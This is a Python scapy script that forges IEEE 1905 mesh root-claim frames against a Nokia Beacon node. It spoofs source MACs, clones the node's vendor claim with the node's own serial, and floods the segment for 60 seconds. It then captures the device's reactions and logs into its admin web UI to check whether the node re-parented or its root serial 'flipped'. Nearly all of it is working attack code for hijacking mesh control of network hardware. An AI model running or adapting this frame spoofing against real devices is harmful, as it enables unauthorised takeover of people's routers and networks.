"""SERIAL-MATCH BSGS root claim onto 193's LAN port (where 195 was cabled).
Root claim carries 193's OWN rgw serial ALCLB2B28282 (the code in its rgw slot),
structure cloned from 193's native 0b001a claim, two source variants: PC MAC and 195 MAC.
Baseline first (193 must be transmitting BSGS on this segment or we abort - no blind firing).
Reaction tells: 193's claims carry our MAC as root (reparent), APCFG_RESPONSE, or challenge.
Then live 18.1 read: workMode / root_info / is_rgwSerialNo flip check."""
import os, sys, struct, time, datetime
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
os.environ.setdefault("ProgramFiles(x86)", r"C:\Program Files (x86)")
os.environ["PATH"] = r"C:\Program Files\Npcap\W64;" + os.environ.get("PATH", "")
sys.path.insert(0, os.getcwd())
from scapy.all import conf, Ether, Raw, sendp, sniff
from scapy.utils import wrpcap

names = list(conf.ifaces)
guid = next((n for n in names if conf.ifaces[n].name == "Ethernet 4"), None)
iobj = conf.ifaces[guid]; tf = iobj.name
pcm = getattr(iobj, "mac", None) or "MAC_29"
def h2b(m): return bytes.fromhex(m.replace(":", ""))
MCAST = "MAC_03"
M193 = "MAC_17"; M195 = "MAC_24"
S193 = "ALCLB2B28282"                       # THE CODE: 193's own rgw serial
# 193's native BSGS claim: 0b001a + e03005 01 0014 f74dc472 0101 | 0c <serial12> | 01010006 <mac4>
PFX  = bytes.fromhex("0b001ae03005010014f74dc4720101")
SERH = b"\x0c"
MACTH = bytes.fromhex("01010006")
print("iface", tf, "| PC-MAC", pcm, "| root-claim serial =", S193, "(193's own - the serial match)")

def m1(mtype, mid, fid, flags=0x80):
    return struct.pack(">BH H B B", 0, mtype, mid & 0xFFFF, fid, flags)

def native_root(serial_b, tlv_mac, mid):
    return m1(0x0004, mid, 0) + PFX + SERH + serial_b + MACTH + tlv_mac

payloads = [
    ("pc-root",   h2b(pcm), native_root(S193.encode(), h2b(pcm[:8]), 0xB000)),
    ("195-root",  h2b(M195), native_root(S193.encode(), h2b("e0:1f:2b"), 0xB004)),
]
# topology + autoconfig-search keep the 1905 channel warm
payloads.append(("topo", h2b(pcm),
                m1(0x0000, 0xB100, 0) + b"\xc0\x01\x00" + b"\x06" + h2b(M193) +
                bytes.fromhex("0d0001000e00010080000201018100020100b300010200000000000000")))
payloads.append(("apcfg-srch", h2b(pcm), m1(0x0007, 0xB200, 0, 0xc0) +
                b"\xc0\x01\x00" + b"\x06" + h2b(M193) +
                bytes.fromhex("0d0001000e00010080000201018100020100b300010200000000000000")))

# ---- baseline: 193 MUST be alive on this segment ----
print("\n== 10s baseline ==")
pre = sniff(iface=tf, timeout=10, count=500)
pre193 = [p for p in pre if len(bytes(p)) > 16 and p[Ether].src.lower() == M193]
pre1905 = [p for p in pre193 if bytes(p)[12:14].hex() == "893a"]
print("193 frames: total=%d 1905=%d" % (len(pre193), len(pre1905)))
if not pre1905:
    print("!! 193 not transmitting 1905/BSGS on this segment - wrong port or 193 off.")
    print("   (if PC is on 193's 18.1/LAN port, 193's BSGS agent should be here)")
    print("ABORT - no blind firing. Check cable/port, say 'retry' when 193 is confirmed up.")
    print("DONE"); sys.exit(0)
for p in pre1905[:3]:
    r = bytes(p); body = r[14:]
    print("  193 1905 mtype=0x%04x: %s" % (struct.unpack(">H", body[1:3])[0],
          " ".join("%02x" % x for x in body[:40])))

print("\n== serial-match fire, 60s ==")
t_end = time.time() + 60; n = 0; i = 0
while time.time() < t_end:
    nm, src, p = payloads[i % len(payloads)]; i += 1
    sendp(Ether(src=src, dst=MCAST) / Raw(p), iface=tf, verbose=False); n += 1
    sendp(Ether(src=src, dst=M193) / Raw(p), iface=tf, verbose=False); n += 1
    time.sleep(0.15)
print("sent:", n)

ts = datetime.datetime.now().strftime("%H%M%S")
outf = os.path.join(os.getcwd(), "out", "pc193_serialmatch_%s.pcap" % ts)
print("\n== 45s reaction capture ==")
pk = sniff(iface=tf, timeout=45, count=2500)
wrpcap(outf, pk)
MT = {0:"TOPO_DISC",1:"TOPO_NOTIF",2:"TOPO_QUERY",3:"TOPO_RESP",4:"VENDOR",5:"LMQ",6:"LMR",7:"APCFG_SRCH",8:"APCFG_RESP"}
c_rep = c_apr = c_chal = 0
samples = []
for p in pk:
    r = bytes(p)
    if len(r) < 16 or r[12:14].hex() != "893a": continue
    src = p[Ether].src.lower(); body = r[14:]
    mt = struct.unpack(">H", body[1:3])[0]
    if src != M193: continue
    if h2b(pcm[:12]) in body or h2b("e01f2bd1b381") in body:
        c_rep += 1
    if mt == 8: c_apr += 1
    if mt == 4 and PFX[:8] not in body:
        c_chal += 1
    if len(samples) < 8 and mt in (0,4,7,8):
        samples.append((MT.get(mt, "0x%x" % mt), body[:44]))
print("193 claims now carrying PC/195 MAC as root (RE-PARENT):", c_rep)
print("193 APCFG_RESPONSE:", c_apr)
print("193 new-structure vendor (challenge/submit):", c_chal)
for tag, b in samples:
    print("   193 %-10s: %s" % (tag, " ".join("%02x" % x for x in b)))

print("\n== 193 UI @18.1 live (flip check) ==")
from nokia_beacon2 import Beacon2
PASS = os.environ.get("NOKIA_PASS", "__NOKIA_UI_PASS__")
try:
    nn = Beacon2("192.168.18.1", "admin", PASS)
    if nn.login():
        wm = nn.get("whw_beacon_mode_app_status_web_app.cgi?getWorkMode").get("workMode")
        ms = nn.get("mesh_status_web_app.cgi")
        print("workMode:", wm)
        print("root_info:", ms.get("root_info"))
        print("is_rgwSerialNo:", ms.get("is_rgwSerialNo"))
        print("beacons:", ms.get("beacon_detail"))
        if [s.get("SerialNumber") for s in (ms.get("is_rgwSerialNo") or [])] != [S193]:
            print("\n*** FLIP: rgw serial moved off its own slot ***")
    else:
        print("18.1 login FAILED:", nn.login())
except Exception as ex:
    print("18.1 unreachable:", str(ex)[:70])
print("DONE - if any flip/reparent signal: PULL THE PC, re-plug 193 to main net, I start the Beryl adoption watch.")


